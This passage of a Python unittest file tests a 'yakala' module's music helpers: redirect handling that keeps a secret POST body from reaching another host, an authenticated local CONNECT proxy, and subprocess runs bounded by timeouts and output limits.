                with self.subTest(location=location), self.assertRaises(ValueError):
                    yakala._agent_music_http('https://youtube.com/watch?v=abcdefghijk', platform='youtube',
                                             deadline=time.monotonic() + 5, limit=1000)
            self.assertEqual(connect.call_count, 1)

    def test_provider_redirect_never_replays_secret_post_to_other_host(self):
        response = mock.Mock(status=307)
        connection = mock.Mock()
        connection.getresponse.return_value = response
        with mock.patch('http.client.HTTPConnection', return_value=connection), mock.patch.object(
                yakala, '_agent_music_connect', return_value=mock.Mock()) as connect:
            with self.assertRaises(ValueError):
                yakala._agent_music_http('https://api.audd.io/', deadline=time.monotonic() + 5,
                                         limit=1000, body=TOKEN.encode(), content_type='multipart/form-data')
        self.assertEqual(connect.call_count, 1)
        self.assertEqual(connection.request.call_args.args[:2], ('POST', '/'))

    def test_live_proxy_authentication_and_bounded_numeric_tunnel(self):
        from v3_yakala_helpers import serve
        port = serve(self, lambda request, *_: request.sendall(request.recv(1000)))
        def dial(*args, **kwargs):
            return socket.create_connection(('127.0.0.1', port), timeout=2)
        with mock.patch.object(yakala, '_agent_music_connect', side_effect=dial) as connect, \
                yakala._AgentMusicProxy('youtube', time.monotonic() + 5) as gateway:
            with socket.create_connection(gateway.server.server_address, timeout=2) as rejected:
                rejected.sendall(b'CONNECT youtube.com:443 HTTP/1.1\r\n\r\n')
                self.assertIn(b'407', rejected.recv(1000))
            connect.assert_not_called()
            with socket.create_connection(gateway.server.server_address, timeout=2) as client:
                header = 'CONNECT youtube.com:443 HTTP/1.1\r\nProxy-Authorization: Basic ' + gateway.login.decode() + '\r\n\r\n'
                client.sendall(header.encode())
                self.assertIn(b'200', client.recv(1000))
                client.sendall(b'fixture payload')
                self.assertEqual(client.recv(1000), b'fixture payload')
            self.assertEqual(gateway.requests, 1)
            self.assertEqual(gateway.bytes, len(b'fixture payload') * 2)

CHILD = 'import time; time.sleep(60)'

class MusicHelperTest(YakalaCase):
    def setUp(self):  # Windows holds the folder of a helper that was just ended for some milliseconds more
        self.make_vault(tempfile.TemporaryDirectory(prefix='yakala-', ignore_cleanup_errors=True))

    def run_helper(self, code, **options):
        started = time.monotonic()
        output = yakala._agent_music_run([sys.executable, '-I', '-c', code, CHILD], self.root, timeout=30, limit=1024, **options)
        self.assertLess(time.monotonic() - started, 25)
        return output

    def test_a_descendant_that_keeps_the_output_open_does_not_hold_the_call(self):
        code = ('import os, subprocess, sys; os.write(1, b"ses"); '
                'subprocess.Popen([sys.executable, "-I", "-c", sys.argv[1]], stdin=subprocess.DEVNULL)')
        self.assertEqual(self.run_helper(code), b'ses')

    def test_the_input_arrives_whole_and_may_be_left_unread(self):
        sample = bytes(range(256)) * 4096
        self.assertEqual(self.run_helper('import sys; print(len(sys.stdin.buffer.read()), end="")', input_bytes=sample), b'1048576')
        self.assertEqual(self.run_helper('print("tamam", end="")', input_bytes=sample), b'tamam')

    def test_a_flood_a_failure_and_a_late_helper_are_refused(self):
        for code, error, timeout in (('import os; os.write(1, b"x" * 4096)', TimeoutError, 30),
                                     ('raise SystemExit(3)', ValueError, 30), (CHILD, TimeoutError, 0.3)):
            with self.subTest(code=code), self.assertRaises(error):
                yakala._agent_music_run([sys.executable, '-I', '-c', code], self.root, timeout, 1024)

if __name__ == '__main__':
    unittest.main()
